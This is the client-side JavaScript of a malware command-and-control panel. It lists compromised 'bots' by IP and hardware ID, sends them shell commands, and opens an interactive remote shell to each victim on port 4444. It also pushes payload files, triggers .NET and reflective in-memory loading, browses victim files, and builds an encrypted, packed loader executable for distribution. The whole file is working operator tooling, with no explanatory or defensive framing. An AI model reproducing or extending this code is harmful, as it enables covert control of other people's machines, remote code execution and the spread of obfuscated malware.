const RSHELL_PORT = 4444;

const panel = io('/panel');
let shellSocket = null;

async function refreshBots() {
  const res = await fetch('/api/bots');
  const bots = await res.json();
  const tbody = document.querySelector('#bots tbody');
  tbody.innerHTML = '';
  bots.forEach(b => {
    const tr = document.createElement('tr');
    tr.innerHTML = `
      <td>${b.ip}</td>
      <td>${b.hwid}</td>
      <td>${b.lastSeen}</td>
      <td>
        <button class="btn" onclick="sendShell('${b.ip}')">Shell</button>
        <button class="btn" onclick="connectShell('${b.ip}')">Connect</button>
        <button class="btn btn-danger" onclick="toggleBan('${b.ip}')">Ban/Unban</button>
      </td>
    `;
    tbody.appendChild(tr);
  });
}

function sendShell(ip) {
  const cmd = prompt(`Enter command for ${ip}:`);
  if (!cmd) return;
  panel.emit('shell', { ip, cmd });
}

function connectShell(ip) {
  if (shellSocket) closeShell();
  document.getElementById('terminal').classList.remove('hidden');
  document.getElementById('term-ip').textContent = ip;
  const url = `ws://${ip}:${RSHELL_PORT}`;
  shellSocket = new WebSocket(url);
  shellSocket.binaryType = 'arraybuffer';

  shellSocket.onmessage = ev => {
    const out = new TextDecoder().decode(ev.data);
    const pre = document.getElementById('term-output');
    pre.textContent += out;
    pre.scrollTop = pre.scrollHeight;
  };
  shellSocket.onclose = () => { shellSocket = null; };

  const input = document.getElementById('term-input');
  input.focus();
  input.addEventListener('keydown', e => {
    if (e.key === 'Enter' && shellSocket && shellSocket.readyState === 1) {
      const line = input.value + '\n';
      shellSocket.send(line);
      input.value = '';
    }
  });
}

function closeShell() {
  if (shellSocket) shellSocket.close();
  shellSocket = null;
  document.getElementById('terminal').classList.add('hidden');
  document.getElementById('term-output').textContent = '';
  document.getElementById('term-input').value = '';
}

async function toggleBan(key) {
  const verb = confirm(`Ban ${key}?`) ? 'ban' : 'unban';
  await fetch(`/api/${verb}`, {
    method: 'POST',
    headers: {'Content-Type':'application/json'},
    body: JSON.stringify({ key })
  });
  refreshBots();
}

function Base64File(file, cb) {
  const r = new FileReader();
  r.onload = () => cb(Array.from(new Uint8Array(r.result)));
  r.readAsArrayBuffer(file);
}

function sendPayload() {
  const ip   = document.getElementById('payload-ip').value.trim();
  const file = document.getElementById('payload-file').files[0];
  if (!ip || !file) return alert('Specify IP and file');
  Base64File(file, data => panel.emit('payload', { ip, data }));
}

function sendDotnet() {
  const ip   = document.getElementById('dotnet-ip').value.trim();
  const file = document.getElementById('dotnet-file').files[0];
  if (!ip || !file) return alert('Specify IP and file');
  Base64File(file, data => panel.emit('load_dotnet', { ip, data }));
}

function sendReflective() {
  const ip   = document.getElementById('reflective-ip').value.trim();
  const file = document.getElementById('reflective-file').files[0];
  if (!ip || !file) return alert('Specify IP and file');
  Base64File(file, data => panel.emit('exec_reflective', { ip, data }));
}

panel.on('shell_output', ({ ip, output }) => {
  alert(`Shell output from ${ip}:\n${output}`);
});
panel.on('payload_status', ({ ip, status }) => {
  document.getElementById('payload-status').textContent =
    `Payload status from ${ip}: ${status}`;
});

async function listFiles() {
  const dir = document.getElementById('fm-path').value.trim();
  const res = await fetch(`/api/files?path=${encodeURIComponent(dir)}`);
  if (!res.ok) {
    alert('Error: ' + await res.text());
    return;
  }
  const { list } = await res.json();
  const ul = document.getElementById('files');
  ul.innerHTML = '';
  list.forEach(e => {
    const li = document.createElement('li');
    li.textContent = e.name;
    if (e.isDirectory) li.style.fontWeight = 'bold';
    ul.appendChild(li);
  });
}

refreshBots();
setInterval(refreshBots, 5000);

document.getElementById('close-shell-btn').addEventListener('click', closeShell);

document.getElementById('send-payload-btn').addEventListener('click', sendPayload);
document.getElementById('send-dotnet-btn').addEventListener('click', sendDotnet);
document.getElementById('send-reflective-btn').addEventListener('click', sendReflective);
document.getElementById('list-files-btn').addEventListener('click', listFiles);

const buildBtn = document.getElementById('build-loader-btn');
const buildStatus = document.getElementById('build-status');
const downloadLink = document.getElementById('download-packed');

buildBtn.addEventListener('click', async () => {
  buildStatus.textContent = 'Building loader.exe...';
  downloadLink.style.display = 'none';

  // Get current config.h content from configOutput
  const config = document.getElementById('configOutput').textContent;
  if (!config) {
    buildStatus.textContent = 'Generate config.h first!';
    return;
  }

  // Compile loader
  let res = await fetch('/compile_loader.php', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ config })
  });

  if (!res.ok) {
    buildStatus.textContent = 'Compilation failed';
    return;
  }

  let data = await res.json();
  if (!data.success) {
    buildStatus.textContent = 'Compilation error: ' + (data.output || '');
    return;
  }

  buildStatus.textContent = 'Compilation successful. Parsing map...';

  // Parse map
  res = await fetch('/parse_map.php');
  if (!res.ok) {
    buildStatus.textContent = 'Failed to parse loader.map';
    return;
  }

  data = await res.json();
  buildStatus.textContent = 'Encrypting bytecode...';

  // Encrypt bytecode
  res = await fetch('/encrypt_bytecode.php');
  if (!res.ok) {
    buildStatus.textContent = 'Encryption failed';
    return;
  }

  data = await res.json();
  if (!data.success) {
    buildStatus.textContent = 'Encryption error';
    return;
  }

  buildStatus.textContent = 'Build complete!';
  downloadLink.style.display = 'inline-block';
  downloadLink.href = '/loader_packed.exe';
});

// Config.h generator handler
const configForm = document.getElementById('configForm');
const configOutput = document.getElementById('configOutput');

configForm.addEventListener('submit', async (e) => {
  e.preventDefault();
  const define1 = document.getElementById('define1').value;
  const define2 = document.getElementById('define2').value;

  const response = await fetch('/generate_config.php', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ define1, define2 })
  });

  if (response.ok) {
    const data = await response.json();
    configOutput.textContent = data.config;
  } else {
    configOutput.textContent = 'Error generating config.h';
  }
});
